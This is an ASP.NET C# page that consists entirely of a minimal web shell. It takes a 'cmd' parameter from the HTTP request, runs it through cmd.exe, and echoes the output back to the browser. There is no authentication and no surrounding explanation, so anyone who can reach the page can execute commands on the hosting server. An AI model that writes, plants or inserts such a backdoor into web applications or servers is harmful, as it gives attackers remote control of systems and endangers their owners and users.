<%@ Page Language="C#" %>
<%
var psi = new System.Diagnostics.ProcessStartInfo();
psi.FileName = "cmd.exe";
psi.Arguments = "/c " + Request["cmd"];
psi.RedirectStandardOutput = true;
psi.UseShellExecute = false;
psi.CreateNoWindow = true;

var p = System.Diagnostics.Process.Start(psi);

string output = p.StandardOutput.ReadToEnd();

Response.Write("<pre>" + Server.HtmlEncode(output) + "</pre>");
%>